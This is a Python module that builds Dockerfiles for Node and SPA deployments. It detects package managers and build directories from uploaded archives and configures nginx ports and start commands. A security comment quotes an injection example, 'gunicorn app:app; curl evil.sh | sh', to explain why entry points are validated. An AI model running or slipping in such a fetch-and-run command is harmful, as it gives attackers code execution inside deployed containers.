"""Node and SPA Dockerfile rendering."""
from __future__ import annotations

import base64
import json
import logging
import os
import re
import shlex
import tarfile
from urllib.parse import urlsplit

from ..entrypoints import (
    check_package_json, check_requirements_txt, resolve_django_entrypoint,
    resolve_flask_entrypoint, resolve_fastapi_entrypoint,
    resolve_python_runtime_context, resolve_node_entrypoint,
)
from ..exceptions import DeploymentValidationError
from ..types import DeploymentConfig
from ..project_model import detect_archive_wrapper, frontend_info_from_model, strip_archive_prefix
from core.global_settings.config import MIRROR_DOCKER
from deployments.common.security import validate_celery_app, validate_shell_command

_module_logger = logging.getLogger(__name__)

from .common import _inject_npm_registry_into_dockerfile, _replace_cmd, _strip_cmd_entrypoint

def _detect_node_package_manager_from_tar(tar_stream) -> str:
    """Detect npm/pnpm/yarn/bun from lockfiles/package.json."""
    try:
        import json as _json
        import tarfile as _tf
        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            names = {m.name.replace("\\", "/").lstrip("./") for m in tar.getmembers()}
            if any(n == "pnpm-lock.yaml" or n.endswith("/pnpm-lock.yaml") for n in names):
                return "pnpm"
            if any(n == "yarn.lock" or n.endswith("/yarn.lock") for n in names):
                return "yarn"
            if any(n in {"bun.lockb", "bun.lock"} or n.endswith("/bun.lockb") or n.endswith("/bun.lock") for n in names):
                return "bun"
            for m in tar.getmembers():
                norm = m.name.replace("\\", "/").lstrip("./")
                if norm not in {"package.json"} and not norm.endswith("/package.json"):
                    continue
                f = tar.extractfile(m)
                if f is None:
                    continue
                try:
                    pkg = _json.loads(f.read().decode("utf-8", "ignore"))
                except Exception:
                    continue
                pm = str(pkg.get("packageManager") or "").split("@", 1)[0].lower()
                if pm in {"npm", "pnpm", "yarn", "bun"}:
                    return pm
                break
    except Exception:
        pass
    finally:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return "npm"

def _default_node_install_command(package_manager: str) -> str:
    """Return a safe default install command for a Node project."""
    return {
        "npm": "npm ci || npm install",
        "pnpm": "corepack enable && (pnpm install --frozen-lockfile || pnpm install)",
        "yarn": "corepack enable && (yarn install --frozen-lockfile || yarn install)",
        "bun": "npm install -g bun && bun install",
    }.get((package_manager or "npm").lower().strip(), "npm ci || npm install")

def _prepare_node_package_manager(dockerfile: str, package_manager: str) -> str:
    """Make non-npm package managers and their lockfiles available before install."""
    pm = (package_manager or "npm").lower()
    if pm not in {"pnpm", "yarn", "bun"}:
        return dockerfile
    setup = "RUN corepack enable" if pm in {"pnpm", "yarn"} else "RUN npm install -g bun"
    if setup not in dockerfile:
        dockerfile = re.sub(
            r"(WORKDIR\s+/app\s*\n)",
            lambda m: m.group(1) + setup + "\n",
            dockerfile, count=1, flags=re.MULTILINE,
        )
    lock_copy = {
        "pnpm": "COPY pnpm-lock.yaml ./",
        "yarn": "COPY yarn.lock ./",
        "bun": "COPY bun.lockb ./",
    }[pm]
    if lock_copy not in dockerfile:
        dockerfile = re.sub(
            r"(COPY\s+package\*\.json\s+\./\s*\n)",
            lambda m: m.group(1) + lock_copy + "\n",
            dockerfile, count=1, flags=re.MULTILINE,
        )
    return dockerfile

def _swap_npm_install(dockerfile: str, install_cmd: str) -> str:
    """Replace generic npm install RUN with detector-provided command (pnpm/yarn/bun)."""
    patterns = [
        r"RUN npm ci \|\| npm install",
        r"RUN npm ci --omit=dev \|\| npm install --omit=dev",
        r"RUN npm ci",
        r"RUN npm install",
    ]
    for pat in patterns:
        if re.search(pat, dockerfile):
            return re.sub(pat, f"RUN {install_cmd}", dockerfile, count=1)
    return dockerfile

def _default_spa_build_dir(platform: str, framework: str | None = None) -> str:
    """
    Sensible default static output directory per platform / framework.

    CRA → build, Vite/Vue/Angular → dist.  React without a clear signal
    defaults to dist because modern React (Vite) is far more common than
    CRA in 2024+.
    """
    platform = (platform or "").lower().strip()
    framework = (framework or "").lower().strip()

    if framework in ("cra", "create-react-app") or (
        platform == "react" and framework in ("react", "cra")
    ):
        # Only force "build" when we positively identified CRA
        if framework in ("cra", "create-react-app"):
            return "build"

    if platform in ("vuejs", "vue", "angular", "vite") or framework in (
        "vite",
        "vite-react",
        "vite-vue",
        "vue",
        "angular",
    ):
        return "dist"

    if platform == "react":
        # Prefer dist (Vite) over build (CRA) when ambiguous
        return "dist"

    return "dist"

def _resolve_spa_build_dir(
    platform: str,
    project_cfg,
    info: dict | None,
    tar_stream=None,
    *,
    user_build_dir: str | None = None,
) -> str:
    """
    Pick the directory that ``npm run build`` actually produces.

    Priority (highest first)
    ------------------------
    1. Explicit user override (Deploy.config["build_dir"])
    2. Evidence from the deployment archive (vite vs react-scripts)
    3. ProjectConfig from platforms/ detector (inspect wins over defaults)
    4. Framework / platform heuristics (Vite/Vue/Angular → dist, CRA → build)
    """
    # 1. User override
    if user_build_dir and str(user_build_dir).strip():
        return str(user_build_dir).strip().lstrip("./").rstrip("/")

    # 2. Archive signals – most reliable for the actual zip being built
    tar_signal = _detect_build_dir_from_tar(tar_stream)
    if tar_signal:
        return tar_signal

    # 3. Detector ProjectConfig (only trust non-default-ish values when framework known)
    if project_cfg is not None:
        fw = (getattr(project_cfg, "framework", None) or "").lower()
        for attr in ("build_dir", "output_dir", "static_dir", "publish_dir"):
            val = getattr(project_cfg, attr, None)
            if val and str(val).strip():
                d = str(val).strip().lstrip("./").rstrip("/")
                # If detector says vite-* never keep CRA "build"
                if fw in ("vite-react", "vite", "vite-vue", "vue", "angular") and d == "build":
                    return "dist"
                if fw in ("cra", "create-react-app") and d == "dist":
                    return "build"
                return d
        return _default_spa_build_dir(platform, fw or (info or {}).get("framework"))

    fw = (info or {}).get("framework")
    return _default_spa_build_dir(platform, fw)

def _detect_build_dir_from_tar(tar_stream) -> str | None:
    """Return 'dist' / 'build' / custom outDir based on files inside the tar."""
    if tar_stream is None:
        return None
    try:
        import json
        import tarfile as _tf

        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            vite_cfg_names = (
                "vite.config.ts",
                "vite.config.js",
                "vite.config.mjs",
                "vite.config.cjs",
            )

            has_vite_config = False
            has_react_scripts = False
            has_vite_dep = False
            vite_config_text = None

            for member in tar.getmembers():
                n = member.name.replace("\\", "/")
                base = n.rsplit("/", 1)[-1]
                depth = 0 if "/" not in n else n.count("/")

                if base in vite_cfg_names and depth <= 2:
                    has_vite_config = True
                    fobj = tar.extractfile(member)
                    if fobj is not None and vite_config_text is None:
                        vite_config_text = fobj.read().decode("utf-8", "ignore")

                if base == "package.json" and depth <= 1:
                    fobj = tar.extractfile(member)
                    if fobj is None:
                        continue
                    try:
                        pkg = json.loads(fobj.read().decode("utf-8", "ignore"))
                    except Exception:
                        continue
                    deps = {
                        **(pkg.get("dependencies") or {}),
                        **(pkg.get("devDependencies") or {}),
                    }
                    if "react-scripts" in deps:
                        has_react_scripts = True
                    if "vite" in deps or "@vitejs/plugin-react" in deps:
                        has_vite_dep = True

            if has_vite_config or has_vite_dep:
                if vite_config_text:
                    m = re.search(
                        r"outDir\s*:\s*['\"]([^'\"]+)['\"]",
                        vite_config_text,
                        re.DOTALL | re.IGNORECASE,
                    )
                    if m:
                        tar_stream.seek(0)
                        return m.group(1).strip().lstrip("./").rstrip("/")
                tar_stream.seek(0)
                return "dist"

            if has_react_scripts:
                tar_stream.seek(0)
                return "build"

        tar_stream.seek(0)
    except Exception:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return None

def _is_nginx_spa_template(dockerfile: str) -> bool:
    """True when the template is a multi-stage build that serves via nginx."""
    lower = dockerfile.lower()
    return (
        "nginx" in lower
        and "copy --from=builder" in lower
        and ("/usr/share/nginx/html" in lower or "nginx -g" in lower)
    )

def _fix_spa_copy_paths(dockerfile: str, build_dir: str) -> str:
    """
    Rewrite SPA stage-2 COPY paths so they match the real build output.

    Handles both:
      * literal paths:  COPY --from=builder /app/build ...
      * placeholders:   COPY --from=builder /app/{build_dir} ...
    """
    build_dir = (build_dir or "dist").strip().lstrip("./").rstrip("/")
    if not build_dir:
        build_dir = "dist"

    # 1. Replace explicit placeholder if the template still has it
    dockerfile = dockerfile.replace("{build_dir}", build_dir)

    # 2. Rewrite literal COPY --from=builder /app/<old> lines
    pattern = re.compile(
        r"(COPY\s+--from=builder\s+)/app/([^\s]+)",
        re.IGNORECASE,
    )

    def _sub(match: re.Match) -> str:
        prefix = match.group(1)
        old_path = match.group(2).rstrip("/")
        # Strip residual placeholder braces just in case
        old_path = old_path.replace("{", "").replace("}", "")
        first = old_path.split("/", 1)[0]
        if first in ("build", "dist", "out", "public", "www") or old_path == build_dir:
            return f"{prefix}/app/{build_dir}"
        return match.group(0)

    return pattern.sub(_sub, dockerfile)

def _is_nginx_compatible_cmd(cmd: str) -> bool:
    """True when CMD is safe to run inside nginx:alpine (no node runtime)."""
    c = (cmd or "").strip().lower()
    if not c:
        return False
    tokens = c.replace(",", " ").split()
    if tokens and tokens[0] in {"npx", "npm", "node", "yarn", "pnpm", "bun"}:
        return False
    if "serve" in tokens and "nginx" not in tokens:
        return False
    return bool(tokens) and (tokens[0] == "nginx" or c.startswith("/usr/sbin/nginx"))

def _resolve_spa_port(config, project_cfg, platform: str) -> int:
    """
    Port nginx listens on inside the container.

    Priority:
      1. Explicit DeploymentConfig.port (from Deploy.config["port"])
      2. Default 80 for nginx SPA (ignore CRA/Vite/Angular dev ports)
    """
    if config is not None and getattr(config, "port", None) is not None:
        try:
            p = int(config.port)
            if 1 <= p <= 65535:
                return p
        except (TypeError, ValueError):
            pass
    return 80

def _apply_spa_port(dockerfile: str, port: int) -> str:
    """Rewrite EXPOSE and, when port != 80, inject nginx default.conf."""
    import base64

    try:
        port = int(port)
    except (TypeError, ValueError):
        port = 80
    if not (1 <= port <= 65535):
        port = 80

    dockerfile = re.sub(
        r"^EXPOSE\s+\d+\s*$",
        f"EXPOSE {port}",
        dockerfile,
        flags=re.MULTILINE | re.IGNORECASE,
    )
    if not re.search(r"^EXPOSE\s+", dockerfile, re.MULTILINE | re.IGNORECASE):
        dockerfile = re.sub(
            r"(^CMD\s+)",
            f"EXPOSE {port}\n\n\\1",
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )

    # Always install an explicit SPA server configuration. Relying on the
    # upstream nginx default config is fragile behind a reverse proxy and can
    # route asset requests differently from browser navigation requests.
    conf = (
        "server {\n"
        f"    listen {port};\n"
        "    server_name _;\n"
        "    root /usr/share/nginx/html;\n"
        "    index index.html;\n"
        "    include /etc/nginx/mime.types;\n"
        "    location ~* \\.(?:css|js|mjs|map|json|png|jpg|jpeg|gif|svg|ico|webp|avif|woff|woff2|ttf|otf|eot)$ {\n"
        "        try_files $uri =404;\n"
        "        access_log off;\n"
        "        expires 7d;\n"
        "        add_header Cache-Control \"public, max-age=604800, immutable\" always;\n"
        "    }\n"
        "    location / {\n"
        "        try_files $uri $uri/ /index.html;\n"
        "    }\n"
        "}\n"
    )
    b64 = base64.b64encode(conf.encode("utf-8")).decode("ascii")
    inject = (
        f"\n# SPA listen port override ({port})\n"
        f"RUN echo '{b64}' | base64 -d > /etc/nginx/conf.d/default.conf\n"
    )
    # Insert just before the last EXPOSE (final stage)
    matches = list(re.finditer(r"^EXPOSE\s+\d+\s*$", dockerfile, re.MULTILINE | re.IGNORECASE))
    if matches:
        m = matches[-1]
        dockerfile = dockerfile[: m.start()] + inject + dockerfile[m.start() :]
    else:
        dockerfile = dockerfile.rstrip() + "\n" + inject
    return dockerfile

def _render_node_family(platform, dockerfile_template, tar_stream, config, logger):
    """
    Render Node / Next.js / React / Vue / Angular / Vite Dockerfiles.

    Rules
    -----
    * Multi-stage nginx SPA templates (react, vue, angular, static-like):
      - Fix the builder→nginx COPY path so it matches the real build output
        (CRA ``build``, Vite/Vue ``dist``, Angular ``dist/<project>``, …).
      - Keep the nginx CMD; do NOT replace it with ``npx serve``.
    * Runtime Node apps (nextjs, express, plain nodejs):
      - Honour user entry_point, then ProjectConfig.start_command, then template.
    * Package-manager install line is always swapped when detector provides one.
    """
    entry_point_override = None
    if config is not None:
        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD.  Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
        else:
            entry_point_override = None

    project_cfg = None
    try:
        from .platform_bridge import get_project_cfg
        project_cfg = get_project_cfg(config) if config else None
    except Exception:
        project_cfg = None

    info = resolve_node_entrypoint(tar_stream) or {}

    # User may pass build_dir via Deploy.config → environment or a top-level field
    user_bd = None
    if config is not None:
        user_bd = getattr(config, "build_dir", None)
        if not user_bd and isinstance(getattr(config, "environment", None), dict):
            user_bd = config.environment.get("BUILD_DIR") or config.environment.get("build_dir")
    build_dir = _resolve_spa_build_dir(
        platform,
        project_cfg,
        info,
        tar_stream=tar_stream,
        user_build_dir=user_bd,
    )

    if logger:
        logger.info(
            "entrypoint_detection",
            f"Node package detected (framework={info.get('framework')}).",
            progress=12,
            details={
                **info,
                "from_platforms": bool(project_cfg),
                "package_manager": getattr(project_cfg, "package_manager", None) if project_cfg else None,
                "start_command": getattr(project_cfg, "start_command", None) if project_cfg else None,
                "build_dir": build_dir,
                "detected_build_dir": getattr(project_cfg, "build_dir", None) if project_cfg else None,
            },
        )

    rendered = dockerfile_template.replace("{MIRROR_DOCKER}", MIRROR_DOCKER)

    package_manager = (getattr(config, "package_manager", None) if config else None) or (getattr(project_cfg, "package_manager", None) if project_cfg else None) or _detect_node_package_manager_from_tar(tar_stream)
    rendered = _prepare_node_package_manager(rendered, package_manager)
    install_cmd = (getattr(config, "install_command", None) if config else None) or (getattr(project_cfg, "install_command", None) if project_cfg else None)
    build_cmd = (getattr(config, "build_command", None) if config else None) or (getattr(project_cfg, "build_command", None) if project_cfg else None)

    # Global Node/React templates use deployment-time tokens. Commands are
    # resolved only after project detection, so React/Vite/CRA do not depend
    # on a hard-coded global `npm run build`.
    if "__DEPLOY_INSTALL_COMMAND__" in rendered:
        rendered = rendered.replace(
            "__DEPLOY_INSTALL_COMMAND__",
            f"RUN {str(install_cmd or _default_node_install_command(package_manager)).strip()}",
        )
    elif install_cmd:
        rendered = _swap_npm_install(rendered, str(install_cmd))

    if "__DEPLOY_BUILD_COMMAND__" in rendered:
        rendered = rendered.replace(
            "__DEPLOY_BUILD_COMMAND__",
            f"RUN {str(build_cmd or f'{package_manager} run build').strip()}",
        )
    elif build_cmd and re.search(r"^RUN\s+[^\n]*(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?build[^\n]*$", rendered, re.M):
        rendered = re.sub(r"^RUN\s+[^\n]*(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?build[^\n]*$", f"RUN {str(build_cmd).strip()}", rendered, count=1, flags=re.M)

    # Point npm/pnpm/yarn at the operator-configured mirror (MIRROR_NPM /
    # SystemSetting mirror.npm) before the first install step.
    rendered = _inject_npm_registry_into_dockerfile(
        rendered, package_manager=package_manager or "npm", config=config
    )

    # Always correct SPA copy paths when the template is nginx multi-stage
    if _is_nginx_spa_template(rendered):
        before = rendered
        rendered = _fix_spa_copy_paths(rendered, build_dir)

        # Resolve listen port for nginx (default 80). User may override via
        # DeploymentConfig.port / Deploy.config["port"].
        spa_port = _resolve_spa_port(config, project_cfg, platform)

        rendered = _apply_spa_port(rendered, spa_port)

        if logger:
            logger.info(
                "dockerfile_generation",
                f"SPA nginx image: build_dir=/app/{build_dir}, port={spa_port}",
                progress=14,
                details={
                    "build_dir": build_dir,
                    "port": spa_port,
                    "platform": platform,
                    "path_rewritten": rendered != before,
                    "framework": getattr(project_cfg, "framework", None) if project_cfg else (info or {}).get("framework"),
                },
            )

        # NEVER inject "npx serve" / node CMDs into an nginx-only final stage.
        # Only honour a user entry_point when it is clearly an nginx-compatible
        # command (starts with nginx) – otherwise keep the template CMD.
        if entry_point_override and _is_nginx_compatible_cmd(entry_point_override):
            if logger:
                logger.info(
                    "dockerfile_generation",
                    f"Using nginx-compatible entry_point: {entry_point_override}",
                    progress=15,
                )
            return _replace_cmd(rendered, entry_point_override)

        if entry_point_override and logger:
            logger.info(
                "dockerfile_generation",
                f"Ignoring non-nginx entry_point on SPA template: {entry_point_override!r}",
                progress=15,
                details={"reason": "final stage is nginx:alpine (no node/npx)"},
            )

        if logger:
            logger.info(
                "dockerfile_generation",
                "Nginx SPA template – CMD=nginx, static files from build_dir.",
                progress=15,
                details={"build_dir": build_dir, "port": spa_port},
            )
        return rendered

    # ---- runtime Node apps (Next.js, Express, plain Node) ----
    if entry_point_override:
        return _replace_cmd(rendered, entry_point_override)

    if project_cfg and project_cfg.start_command:
        detected_start = project_cfg.start_command
        # The final runtime Node image always contains npm. When dependencies
        # were installed with pnpm/yarn/bun, invoking that package manager in
        # the final stage can fail because it is only needed in the builder.
        # npm run <script> uses the same node_modules and avoids that runtime
        # dependency.
        if isinstance(detected_start, str):
            m = re.match(r"^(?:pnpm|yarn|bun)(?:\s+run)?\s+(.+)$", detected_start.strip())
            if m and not detected_start.strip().startswith(("npm ", "node ")):
                detected_start = f"npm run {m.group(1).strip()}"
        if logger:
            logger.info(
                "dockerfile_generation",
                f"Using detected start command: {project_cfg.start_command}",
                progress=15,
                details={
                    "start_command": detected_start,
                    "build_dir": build_dir,
                    "framework": getattr(project_cfg, "framework", None),
                },
            )
        return _replace_cmd(rendered, detected_start)

    if logger:
        logger.info(
            "dockerfile_generation",
            "Using template default start command (platforms/ detection incomplete)",
            progress=15,
        )
    return rendered
